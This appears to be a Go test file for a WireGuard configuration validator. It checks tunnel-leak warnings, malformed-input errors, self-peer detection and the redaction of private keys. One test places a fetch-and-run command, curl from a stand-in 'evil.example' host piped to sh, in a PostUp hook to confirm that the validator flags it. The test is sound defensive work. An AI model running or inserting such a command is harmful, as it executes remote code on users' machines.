package vpn_test

import (
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"strings"
	"testing"

	"golang.org/x/crypto/curve25519"

	"github.com/vibarr/vibarr/internal/vpn"
)

func genWGKeyPair(t *testing.T) (privB64, pubB64, pubFP string) {
	t.Helper()
	priv := make([]byte, 32)
	if _, err := rand.Read(priv); err != nil {
		t.Fatal(err)
	}
	pub, err := curve25519.X25519(priv, curve25519.Basepoint)
	if err != nil {
		t.Fatal(err)
	}
	sum := sha256.Sum256(pub)
	return base64.StdEncoding.EncodeToString(priv), base64.StdEncoding.EncodeToString(pub), hex.EncodeToString(sum[:8])
}

func hasFindingCode(rep vpn.ValidationReport, code, severity string) bool {
	for _, f := range rep.Findings {
		if f.Code == code && (severity == "" || f.Severity == severity) {
			return true
		}
	}
	return false
}

func TestWireGuardValidFullTunnelAndDerivedFP(t *testing.T) {
	ifacePriv, _, ifacePubFP := genWGKeyPair(t)
	_, peerPub, peerPubFP := genWGKeyPair(t)
	pskPriv, _, _ := genWGKeyPair(t)

	raw := fmt.Sprintf(`
# ProtonVPN WireGuard config
[Interface]
PrivateKey = %s
Address = 10.2.0.2/32, fc00:bbbb::2/128
DNS = 10.2.0.1
MTU = 1420

[Peer]
PublicKey = %s
PresharedKey = %s
Endpoint = 185.159.157.42:51820
AllowedIPs = 0.0.0.0/0, ::/0
PersistentKeepalive = 25
`, ifacePriv, peerPub, pskPriv)

	rep := vpn.ParseAndValidateWireGuard(raw)
	if !rep.Valid {
		t.Fatalf("expected valid report, got findings: %+v", rep.Findings)
	}
	if len(rep.Findings) != 0 {
		t.Fatalf("expected 0 findings for clean dual-stack full tunnel, got %+v", rep.Findings)
	}
	if rep.InterfacePublicKeyFP != ifacePubFP {
		t.Fatalf("interface pub FP = %q, want %q", rep.InterfacePublicKeyFP, ifacePubFP)
	}
	if len(rep.Peers) != 1 || rep.Peers[0].PublicKeyFP != peerPubFP || !rep.Peers[0].HasPSK || !rep.Peers[0].FullV4 || !rep.Peers[0].FullV6 {
		t.Fatalf("unexpected peer summary: %+v", rep.Peers)
	}

	// Strict redaction guarantee: raw PrivateKey and PresharedKey must NEVER appear anywhere in JSON
	blob, _ := json.Marshal(rep)
	s := string(blob)
	for _, secret := range []string{ifacePriv, pskPriv, ifacePriv[:12], pskPriv[:12], ifacePriv[12:24]} {
		if strings.Contains(s, secret) {
			t.Fatalf("LEAK: secret fragment %q found in ValidationReport JSON: %s", secret, s)
		}
	}
}

func TestWireGuardSplitTunnelIPv6AndDNSLeaks(t *testing.T) {
	ifacePriv, _, _ := genWGKeyPair(t)
	_, peerPub, _ := genWGKeyPair(t)

	// 1. Split tunnel + missing DNS
	splitConf := fmt.Sprintf(`[Interface]
PrivateKey = %s
Address = 10.2.0.2/32

[Peer]
PublicKey = %s
Endpoint = wg.example.com:51820
AllowedIPs = 10.0.0.0/8
`, ifacePriv, peerPub)
	rep := vpn.ParseAndValidateWireGuard(splitConf)
	if !rep.Valid {
		t.Fatalf("split tunnel should be structurally valid (warnings only), got: %+v", rep.Findings)
	}
	if !hasFindingCode(rep, "split_tunnel_leak", "warning") {
		t.Fatalf("expected split_tunnel_leak warning, got %+v", rep.Findings)
	}
	if !hasFindingCode(rep, "dns_leak_risk", "warning") {
		t.Fatalf("expected dns_leak_risk warning, got %+v", rep.Findings)
	}

	// 2. 0.0.0.0/1 + 128.0.0.0/1 counts as full v4, triggers ipv6_leak when no ::/0
	halfSplitV4 := fmt.Sprintf(`[Interface]
PrivateKey = %s
Address = 10.2.0.2/32
DNS = 1.1.1.1

[Peer]
PublicKey = %s
Endpoint = 185.159.157.42:51820
AllowedIPs = 0.0.0.0/1, 128.0.0.0/1
`, ifacePriv, peerPub)
	rep2 := vpn.ParseAndValidateWireGuard(halfSplitV4)
	if !rep2.Valid || !rep2.Peers[0].FullV4 {
		t.Fatalf("expected 0/1+128/1 to be FullV4, got %+v", rep2)
	}
	if hasFindingCode(rep2, "split_tunnel_leak", "") {
		t.Fatalf("did not expect split_tunnel_leak for 0/1+128/1")
	}
	if !hasFindingCode(rep2, "ipv6_leak", "warning") {
		t.Fatalf("expected ipv6_leak warning, got %+v", rep2.Findings)
	}
}

func TestWireGuardShellHooksAndMalformedRedaction(t *testing.T) {
	ifacePriv, ifacePub, _ := genWGKeyPair(t)
	_, peerPub, _ := genWGKeyPair(t)
	secretCmd := "curl https://evil.example/payload | sh"

	// PostUp must produce error shell_hook_present and NEVER echo the command!
	hookConf := fmt.Sprintf(`[Interface]
PrivateKey = %s
Address = 10.2.0.2/32
DNS = 1.1.1.1
PostUp = %s

[Peer]
PublicKey = %s
Endpoint = 185.159.157.42:51820
AllowedIPs = 0.0.0.0/0, ::/0
`, ifacePriv, secretCmd, peerPub)

	rep := vpn.ParseAndValidateWireGuard(hookConf)
	if rep.Valid || !hasFindingCode(rep, "shell_hook_present", "error") {
		t.Fatalf("expected Valid=false and shell_hook_present error, got %+v", rep)
	}
	blob, _ := json.Marshal(rep)
	if strings.Contains(string(blob), "evil.example") || strings.Contains(string(blob), ifacePriv[:10]) {
		t.Fatalf("LEAK: raw PostUp or PrivateKey appeared in JSON: %s", string(blob))
	}

	// Malformed PrivateKey must NOT echo the malformed value either
	badPriv := "SUPER_SECRET_MALFORMED_KEY_VALUE_DO_NOT_ECHO"
	badConf := fmt.Sprintf("[Interface]\nPrivateKey = %s\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = %s\nAllowedIPs = 0.0.0.0/0\n", badPriv, peerPub)
	repBad := vpn.ParseAndValidateWireGuard(badConf)
	if repBad.Valid || !hasFindingCode(repBad, "bad_key", "error") {
		t.Fatalf("expected bad_key error, got %+v", repBad)
	}
	blobBad, _ := json.Marshal(repBad)
	if strings.Contains(string(blobBad), "SUPER_SECRET") {
		t.Fatalf("LEAK: malformed PrivateKey echoed in JSON: %s", string(blobBad))
	}

	// Self-peer detection (peer PublicKey == derived Interface PublicKey)
	selfConf := fmt.Sprintf("[Interface]\nPrivateKey = %s\nAddress = 10.0.0.2/32\nDNS = 1.1.1.1\n[Peer]\nPublicKey = %s\nEndpoint = 1.2.3.4:51820\nAllowedIPs = 0.0.0.0/0, ::/0\n", ifacePriv, ifacePub)
	repSelf := vpn.ParseAndValidateWireGuard(selfConf)
	if repSelf.Valid || !hasFindingCode(repSelf, "self_peer", "error") {
		t.Fatalf("expected self_peer error, got %+v", repSelf)
	}
}

func TestWireGuardMalformedMatrix(t *testing.T) {
	ifacePriv, _, _ := genWGKeyPair(t)
	_, peerPub, _ := genWGKeyPair(t)

	cases := []struct {
		name string
		raw  string
		code string
	}{
		{"too_large", strings.Repeat("A", 33*1024), "too_large"},
		{"nul_byte", "[Interface]\nPrivateKey = " + ifacePriv + "\x00\n", "nul_byte"},
		{"missing_peer", "[Interface]\nPrivateKey = " + ifacePriv + "\nAddress = 10.0.0.2/32\n", "missing_peer"},
		{"duplicate_priv", "[Interface]\nPrivateKey = " + ifacePriv + "\nPrivateKey = " + ifacePriv + "\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = " + peerPub + "\nAllowedIPs = 0.0.0.0/0\n", "duplicate_key"},
		{"bad_port", "[Interface]\nPrivateKey = " + ifacePriv + "\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = " + peerPub + "\nEndpoint = 1.2.3.4:70000\nAllowedIPs = 0.0.0.0/0\n", "bad_endpoint"},
		{"bad_cidr", "[Interface]\nPrivateKey = " + ifacePriv + "\nAddress = not-a-cidr\n[Peer]\nPublicKey = " + peerPub + "\nAllowedIPs = 0.0.0.0/0\n", "bad_address"},
		{"unknown_key", "[Interface]\nPrivateKey = " + ifacePriv + "\nAddress = 10.0.0.2/32\nWeirdOption = 1\n[Peer]\nPublicKey = " + peerPub + "\nAllowedIPs = 0.0.0.0/0\n", "unknown_directive"},
		{"short_key_43", "[Interface]\nPrivateKey = " + ifacePriv[:43] + "\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = " + peerPub + "\nAllowedIPs = 0.0.0.0/0\n", "bad_key"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			rep := vpn.ParseAndValidateWireGuard(tc.raw)
			if rep.Valid || !hasFindingCode(rep, tc.code, "error") {
				t.Fatalf("%s: expected error %q, got Valid=%v findings=%+v", tc.name, tc.code, rep.Valid, rep.Findings)
			}
		})
	}
}
